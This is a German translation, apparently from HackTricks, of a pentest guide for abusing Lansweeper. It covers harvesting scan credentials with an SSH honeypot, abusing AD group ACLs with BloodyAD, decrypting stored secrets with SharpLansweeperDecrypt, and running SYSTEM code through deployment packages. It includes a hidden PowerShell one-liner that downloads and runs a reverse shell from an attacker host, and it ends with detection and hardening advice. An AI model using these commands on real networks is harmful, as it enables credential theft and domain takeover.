# <span class="translation-source-anchor" id="lansweeper-abuse-credential-harvesting-secrets-decryption-and-deployment-rce"></span>Lansweeper-Missbrauch: Abgreifen von Anmeldedaten, Entschlüsselung von Geheimnissen und RCE durch Deployment

{{#include ../../banners/hacktricks-training.md}}

Lansweeper ist eine Plattform zur Erkennung und Inventarisierung von IT-Assets, die häufig unter Windows eingesetzt und in Active Directory integriert wird. In Lansweeper konfigurierte Anmeldedaten werden von den Scan-Engines verwendet, um sich über Protokolle wie SSH, SMB/WMI und WinRM bei Assets zu authentifizieren. Fehlkonfigurationen ermöglichen häufig:

- Abfangen von Anmeldedaten, indem ein Scan-Ziel auf einen vom Angreifer kontrollierten Host (Honeypot) umgeleitet wird
- Missbrauch von AD-ACLs, die über Lansweeper-bezogene Gruppen offengelegt werden, um Remotezugriff zu erlangen
- Entschlüsselung der in Lansweeper konfigurierten Geheimnisse auf dem Host (Verbindungszeichenfolgen und gespeicherte Scan-Anmeldedaten)
- Codeausführung auf verwalteten Endpunkten über die Deployment-Funktion (häufig als SYSTEM)

Diese Seite fasst praktische Angriffsabläufe und Befehle zusammen, mit denen sich diese Verhaltensweisen bei Sicherheitsprüfungen ausnutzen lassen.

## <span class="translation-source-anchor" id="1-harvest-scanning-credentials-via-honeypot-ssh-example"></span>1) Scan-Anmeldedaten über einen Honeypot abgreifen (SSH-Beispiel)

Idee: Erstellen Sie ein Scan-Ziel, das auf Ihren Host verweist, und ordnen Sie ihm vorhandene Scan-Anmeldedaten zu. Beim Scan versucht Lansweeper, sich mit diesen Anmeldedaten zu authentifizieren, und Ihr Honeypot fängt sie ab.<sup>[[1]](#references)</sup>

Übersicht der Schritte (Weboberfläche):
- Scannen → Scan-Ziele → Scan-Ziel hinzufügen
  - Typ: IP-Bereich (oder einzelne IP-Adresse) = Ihre VPN-IP
  - Konfigurieren Sie einen erreichbaren SSH-Port (z. B. 2022, falls Port 22 blockiert ist).
  - Deaktivieren Sie den Zeitplan und planen Sie, den Scan manuell auszulösen.
- Scanning → Scanning Credentials → sicherstellen, dass Linux-/SSH-Anmeldedaten vorhanden sind; diese dem neuen Ziel zuordnen (bei Bedarf alle aktivieren)
- Klicken Sie beim Ziel auf „Scan now“.
- Starten Sie einen SSH-Honeypot und rufen Sie den versuchten Benutzernamen und das Passwort ab.

Beispiel mit sshesame:<sup>[[2]](#references)</sup>

```yaml
# sshesame.yaml
server:
  listen_address: 0.0.0.0:2022
```

```bash
# Prefer a current release/container; the package in Debian-derived repositories may be stale
sshesame -config sshesame.yaml

# Or run the maintained container image
docker run --rm -it -p 2022:2022 \
  -v "$PWD/sshesame.yaml:/config.yaml:ro" ghcr.io/jaksi/sshesame
# Expect client banner similar to RebexSSH and cleartext creds
# authentication for user "svc_inventory_lnx" with password "<password>" accepted
# connection with client version "SSH-2.0-RebexSSH_5.0.x" established
```

Erfasste Anmeldedaten anhand von DC-Diensten überprüfen:

```bash
# SMB/LDAP/WinRM checks (NetExec)
netexec smb   inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
netexec ldap  inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
netexec winrm inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Hinweise
- Andere Protokolle sind nicht gleichwertig: Ein SMB-/WinRM-Listener erhält normalerweise eine NTLM-Challenge-Response statt eines Klartextpassworts. Das Knacken oder Weiterleiten hängt von den ausgehandelten Protokollschutzmaßnahmen ab; siehe [Netzwerkvergiftung und Relay-Angriffe](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md). Die SSH-Passwortauthentifizierung ist normalerweise der einfachste Fall, bei dem ein Klartextpasswort erlangt werden kann.
- Bei der SSH-Authentifizierung mit öffentlichem Schlüssel werden dem Server der Benutzername und der Fingerabdruck des öffentlichen Schlüssels offengelegt, **nicht** jedoch der private Schlüssel oder dessen Passphrase. Rufen Sie schlüsselbasierte Anmeldedaten vom kompromittierten Lansweeper-Server ab, statt zu erwarten, dass ein Honeypot sie preisgibt.<sup>[[2]](#references)</sup>
- Viele Scanner geben sich durch eindeutige Client-Banner zu erkennen (z. B. RebexSSH) und versuchen harmlose Befehle (uname, whoami usw.).

### <span class="translation-source-anchor" id="credential-selection-order-matters"></span>Die Reihenfolge der Anmeldedaten ist entscheidend

Bei einem erneuten Scan versucht Lansweeper zuerst erneut die Anmeldedaten, die zuletzt für dieses Asset erfolgreich waren, dann die ausdrücklich zugeordneten Anmeldedaten in ihrer konfigurierten Reihenfolge und schließlich die globalen Anmeldedaten desselben Typs. Ein Honeypot, der die erste Passwortauthentifizierung akzeptiert, wird daher normalerweise keine späteren Ausweich-Anmeldedaten beobachten; während einer autorisierten Prüfung des Anmeldedatenpfads protokollieren und lehnen Sie Versuche ab, wenn das Ziel darin besteht, die vollständige Ausweichsequenz zu überprüfen.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="2-ad-acl-abuse-gain-remote-access-by-adding-yourself-to-an-app-admin-group"></span>2) Missbrauch von AD-ACLs: Fernzugriff durch Hinzufügen des eigenen Kontos zu einer App-Administratorgruppe erlangen

Verwenden Sie BloodHound, um die effektiven Rechte des kompromittierten Kontos aufzulisten. Eine häufige Feststellung ist eine scanner- oder app-spezifische Gruppe (z. B. „Lansweeper Discovery“), die über GenericAll-Rechte für eine privilegierte Gruppe (z. B. „Lansweeper Admins“) verfügt. Wenn die privilegierte Gruppe außerdem Mitglied von „Remote Management Users“ ist, steht WinRM zur Verfügung, sobald wir uns selbst hinzufügen.<sup>[[1]](#references)[[5]](#references)</sup>

Beispiele für die Erfassung:

```bash
# NetExec collection with LDAP
netexec ldap inventory.sweep.vl -u svc_inventory_lnx -p '<password>' --bloodhound -c All --dns-server <DC_IP>

# RustHound-CE collection (zip for BH CE import)
rusthound-ce --domain sweep.vl -u svc_inventory_lnx -p '<password>' -c All --zip
```

GenericAll für eine Gruppe mit BloodyAD ausnutzen (Linux):<sup>[[4]](#references)</sup>

```bash
# Add our user into the target group
bloodyAD --host inventory.sweep.vl -d sweep.vl -u svc_inventory_lnx -p '<password>' \
  add groupMember "Lansweeper Admins" svc_inventory_lnx

# Confirm WinRM access if the group grants it
netexec winrm inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Rufen Sie anschließend eine interaktive Shell auf:

```bash
evil-winrm -i inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Tipp: Kerberos-Vorgänge sind zeitkritisch. Wenn KRB_AP_ERR_SKEW auftritt, synchronisieren Sie zunächst die Zeit mit dem DC:

```bash
sudo ntpdate <dc-fqdn-or-ip>   # or rdate -n <dc-ip>
```

## <span class="translation-source-anchor" id="3-decrypt-lansweeper-configured-secrets-on-the-host"></span>3) Von Lansweeper konfigurierte Geheimnisse auf dem Host entschlüsseln

Auf dem Lansweeper-Server speichert die ASP.NET-Website üblicherweise eine verschlüsselte Verbindungszeichenfolge und einen vom Programm verwendeten symmetrischen Schlüssel. Mit entsprechendem lokalem Zugriff können Sie die DB-Verbindungszeichenfolge entschlüsseln und anschließend gespeicherte Scan-Anmeldedaten auslesen.<sup>[[1]](#references)</sup>

Typische Speicherorte:
- Webkonfiguration: `C:\Program Files (x86)\Lansweeper\Website\web.config`
  - `<connectionStrings configProtectionProvider="DataProtectionConfigurationProvider">` … `<EncryptedData>…`
- Anwendungsschlüssel: `C:\Program Files (x86)\Lansweeper\Key\Encryption.txt`

Verwenden Sie SharpLansweeperDecrypt, um die Entschlüsselung und das Auslesen gespeicherter Anmeldedaten zu automatisieren. Ohne Argumente entschlüsselt die aktuelle ausführbare Datei `web.config`, stellt eine Verbindung zur Datenbank her und gibt alle konfigurierten Scan-Anmeldedaten aus; `-e` unterstützt außerdem die Offline-/manuelle Entschlüsselung, wenn ein verschlüsselter Wert und die Schlüsseldatei bereits vorliegen:<sup>[[3]](#references)</sup>

```powershell
# Automatic: use the default web.config and Encryption.txt locations
.\SharpLansweeperDecrypt.exe

# Manual: decrypt one database value with an explicit key file
.\SharpLansweeperDecrypt.exe -e '<encrypted-base64-value>' `
  -p 'C:\Program Files (x86)\Lansweeper\Key\Encryption.txt'

# The repository also provides LansweeperDecrypt.ps1 when loading .NET tooling is unsuitable
powershell -ExecutionPolicy Bypass -File .\LansweeperDecrypt.ps1
```

Die erwartete Ausgabe umfasst Verbindungsdetails der Datenbank und unverschlüsselte Scan-Anmeldedaten, etwa Windows- und Linux-Konten, die in der gesamten Umgebung verwendet werden. Diese verfügen auf Domänenhosts häufig über erhöhte lokale Rechte:

```text
Inventory Windows  SWEEP\svc_inventory_win  <StrongPassword!>
Inventory Linux    svc_inventory_lnx        <StrongPassword!>
```

Verwenden Sie wiederhergestellte Windows-Scan-Anmeldedaten für privilegierten Zugriff:

```bash
netexec winrm inventory.sweep.vl -u svc_inventory_win -p '<StrongPassword!>'
# Typically local admin on the Lansweeper-managed host; often Administrators on DCs/servers
```

## <span class="translation-source-anchor" id="4-lansweeper-deployment--system-rce"></span>4) Lansweeper-Bereitstellung → RCE als SYSTEM

Als Mitglied von „Lansweeper Admins“ zeigt die Weboberfläche die Bereiche Deployment und Configuration an. Unter Deployment → Deployment packages können Sie Pakete erstellen, die beliebige Befehle auf den ausgewählten Assets ausführen. Lansweeper verwendet ein administratives Scan-Konto, um auf den Taskplaner des Ziels und `C$` zuzugreifen, und erstellt anschließend eine Aufgabe für die Bereitstellung. Wenn das Paket den Ausführungsmodus **Systemkonto** verwendet, wird die Nutzlast als `NT AUTHORITY\SYSTEM` ausgeführt; andere Ausführungsmodi können das zugeordnete Scan-Konto oder den aktuell angemeldeten Benutzer verwenden, prüfen Sie daher den ausgewählten Modus, statt SYSTEM anzunehmen.<sup>[[1]](#references)[[7]](#references)</sup>

Die wichtigsten Schritte:
- Erstellen Sie ein neues Deployment-Paket, das einen PowerShell- oder cmd-Einzeiler ausführt (Reverse Shell, Benutzer hinzufügen usw.).
- Wählen Sie das gewünschte Asset als Ziel aus (z. B. den DC/Host, auf dem Lansweeper ausgeführt wird), und klicken Sie auf „Deploy/Run now“.
- Fangen Sie Ihre Shell als SYSTEM ab.

Beispielnutzlasten (PowerShell):

```powershell
# Simple test
powershell -nop -w hidden -c "whoami > C:\Windows\Temp\ls_whoami.txt"

# Reverse shell example (adapt to your listener)
powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://<attacker>/rs.ps1')"
```

OPSEC
- Bereitstellungsaktionen verursachen viel Aktivität und hinterlassen Protokolle in Lansweeper und den Windows-Ereignisprotokollen. Gehen Sie umsichtig damit um.

### <span class="translation-source-anchor" id="deployment-artifacts-and-a-second-credential-exposure-point"></span>Bereitstellungsartefakte und ein zweiter Punkt, an dem Anmeldedaten offengelegt werden können

Der Scanner schreibt seine Bereitstellungsexecutable über `C$` nach `C:\Windows\LSDeployment`. Paketdateien werden normalerweise aus `DefaultPackageShare$` gelesen, das durch `C:\Program Files (x86)\Lansweeper\PackageShare` bereitgestellt wird, oder aus einer paketspezifischen Freigabe für einen IP-Bereich. Wichtig ist, dass Lansweeper dokumentiert, dass die Anmeldedaten für die Paketfreigabe **in reversibel verschlüsselter Form in der Registrierung jedes Computers gespeichert werden, der eine Bereitstellung erhält**. Betrachten Sie einen kompromittierten verwalteten Endpunkt als möglichen Offenlegungspunkt für das Konto dieser Freigabe. Untersuchen Sie bei der Rekonstruktion von Lansweeper-Aktivitäten das Bereitstellungsverzeichnis, den Verlauf geplanter Aufgaben und die konfigurierten Paketfreigaben.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="detection-and-hardening"></span>Erkennung und Absicherung

- Schränken Sie anonyme SMB-Aufzählungen ein oder deaktivieren Sie sie. Überwachen Sie RID-Cycling und ungewöhnliche Zugriffe auf Lansweeper-Freigaben.
- Ausgangsverkehrskontrollen: Blockieren oder beschränken Sie ausgehende SSH-/SMB-/WinRM-Verbindungen von Scannerhosts stark. Lösen Sie bei nicht standardmäßigen Ports (z. B. 2022) und ungewöhnlichen Client-Bannern wie Rebex einen Alarm aus.
- Schützen Sie `Website\\web.config` und `Key\\Encryption.txt`. Lagern Sie Geheimnisse in einem Tresor und rotieren Sie sie, wenn sie offengelegt wurden. Ziehen Sie Dienstkonten mit minimalen Berechtigungen und, sofern praktikabel, gMSA in Betracht.
- AD-Überwachung: Lösen Sie bei Änderungen an Lansweeper-bezogenen Gruppen (z. B. „Lansweeper Admins“, „Remote Management Users“) sowie bei ACL-Änderungen, die GenericAll-/Write-Mitgliedschaften in privilegierten Gruppen gewähren, einen Alarm aus.
- Überprüfen Sie die Erstellung, Änderung und Ausführung von Deployment-Paketen und korrelieren Sie neue geplante Remoteaufgaben mit Schreibvorgängen in `C:\Windows\LSDeployment`; lösen Sie einen Alarm aus, wenn Pakete `cmd.exe`/`powershell.exe` starten oder unerwartete ausgehende Verbindungen herstellen.
- Gewähren Sie den Anmeldedaten für Paketfreigaben nur die Berechtigung **Lesen und Ausführen** und verwenden Sie sie niemals erneut für die Administration. Bevorzugen Sie nach Möglichkeit eine agentenbasierte Inventarisierung: Wenn alle Computer von einem Agenten gescannt werden und das Bereitstellungsmodul nicht verwendet wird, benötigt Lansweeper keine gespeicherten Computer-Scan-Anmeldedaten.<sup>[[6]](#references)[[7]](#references)</sup>

## <span class="translation-source-anchor" id="related-topics"></span>Verwandte Themen
- [SMB-/LSA-/SAMR-Aufzählung und RID-Zyklen](../../network-services-pentesting/pentesting-smb/rpcclient-enumeration.md)
- [Kerberos-Authentifizierung und Überlegungen zur Uhrzeitabweichung](kerberos-authentication.md)
- [BloodHound-Pfadanalyse](bloodhound.md)
- [WinRM-Nutzung und laterale Bewegung](../lateral-movement/winrm.md)



## <span class="translation-source-anchor" id="references"></span>Quellen
- [1] [HTB: Sweep — Lansweeper-Scans, AD-ACLs und Geheimnisse ausnutzen, um einen DC zu übernehmen (0xdf)](https://0xdf.gitlab.io/2025/08/14/htb-sweep.html)
- [2] [sshesame (SSH-Honeypot)](https://github.com/jaksi/sshesame)
- [3] [SharpLansweeperDecrypt](https://github.com/Yeeb1/SharpLansweeperDecrypt)
- [4] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [5] [BloodHound CE](https://github.com/SpecterOps/BloodHound)
- [6] [Scan-Anmeldedaten erstellen und zuordnen — Lansweeper Classic](https://docs.lansweeper.com/classic/docs/create-and-map-scanning-credentials)
- [7] [Bereitstellungsanforderungen — Lansweeper Classic](https://docs.lansweeper.com/classic/docs/deployment-requirements)
{{#include ../../banners/hacktricks-training.md}}
